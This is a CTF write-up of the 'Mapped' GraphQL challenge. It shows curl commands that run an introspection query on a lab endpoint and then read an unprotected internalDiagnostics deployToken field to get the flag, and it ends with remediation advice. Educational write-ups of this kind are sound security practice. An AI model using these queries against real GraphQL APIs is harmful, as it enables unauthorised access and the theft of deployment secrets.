---
title: "HackTheWeb CTF 2026: Mapped (Web, GraphQL)"
description: "Introspection reveals an internal query leaking a deploy token."
date: 2026-12-10 16:30:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, graphql, introspection]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / GraphQL introspection |
| **Difficulty** | Easy (100 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{ea25e52c3caa9cd53be81ba457c972c3}` |
| **Solved By** | **0xR3v3ng3r** |

---

![Mapped: overview](/assets/img/posts/hacktheweb/hacktheweb-mapped-01-brief.svg){: .shadow .rounded-10 }


### GraphQL introspection exposing an internal query

**Overview.** Mapped is the "Trackline" issue tracker, served entirely by **a single GraphQL endpoint**. Briefing: *"the API is proud of being self-describing. It describes a little more than the team meant to ship."* Introspection is enabled and reveals more than intended.

**Reconnaissance.** I confirm the endpoint, then query the schema through introspection:

```bash
curl -s "$BASE/graphql" -H 'content-type: application/json' \
 --data '{"query":"{__schema{queryType{name} types{name fields{name}}}}"}'
```

The response lists the types and, above all, the fields of the root `Query`:

```json
"Query": [ {"name":"issues"}, {"name":"issueById"}, {"name":"projects"},
           {"name":"internalDiagnostics"} ]
"Diagnostics": [ {"name":"buildSha"}, {"name":"region"}, {"name":"uptimeSeconds"},
                 {"name":"schemaVersion"}, {"name":"deployToken"} ]
```

**Vulnerability analysis.** An undocumented **`internalDiagnostics`** query returns a `Diagnostics` type that includes a **`deployToken`** field, typically a secret. Nothing restricts access to this field: introspection reveals it and no authorization check protects the resolver.

**Exploitation.** It is enough to ask for the field:

```bash
curl -s "$BASE/graphql" -H 'content-type: application/json' \
 --data '{"query":"{internalDiagnostics{deployToken}}"}'
# {"data":{"internalDiagnostics":{"deployToken":"WEBVERSE{...}"}}}
```

**Exploit.** The code above is the full exploit for this challenge (Python standard library only, in the master exploit).

**Flag:** `WEBVERSE{ea25e52c3caa9cd53be81ba457c972c3}`

**The logic behind the flaw.** GraphQL exposes its full schema through introspection by default, which is convenient in development but turns any "hidden" feature into a publicly discoverable one. Here the developer added an admin query (`internalDiagnostics`) assuming that, since it is not in the UI, nobody would find it: that is security through obscurity. Once introspection is on, "not bound in the interface" does not mean "inaccessible": an attacker reads the schema and calls the resolver directly, and the resolver enforces no access control.

**Remediation.** Disable introspection in production (and the GraphiQL/playground mode). Above all, do not rely on obscurity: every sensitive resolver must enforce **explicit authorization** (admin role required for `internalDiagnostics`), and secrets such as a `deployToken` should never be exposed through the application API. Separate the administration surface from the public one (distinct endpoint or scope), apply a query allowlist (persisted queries) where possible, and treat the schema as sensitive data.


![Mapped: exploit run](/assets/img/posts/hacktheweb/hacktheweb-mapped-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **0xR3v3ng3r***
